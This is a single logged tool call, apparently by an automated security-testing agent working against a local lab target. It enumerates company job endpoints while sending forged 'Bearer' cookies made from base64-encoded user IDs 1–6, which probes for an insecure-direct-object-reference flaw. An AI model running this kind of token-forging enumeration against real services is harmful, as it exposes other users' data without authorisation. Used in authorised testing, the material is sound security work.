# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"修正组合上限为36，遍历公司1-6 × Cookie ID 1-6","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"headers":{"Cookie":"access_token=\"Bearer {{params(c)}}\""},"max-body-size":2048,"max-requests":40,"timeout":10,"url":"http://127.0.0.1:32929/company/{{int(1-6)}}/jobs","variables":{"c":["MQ==","Mg==","Mw==","NA==","NQ==","Ng=="]}},"identifier":"idor_cookie_id_enum_retry"}
```

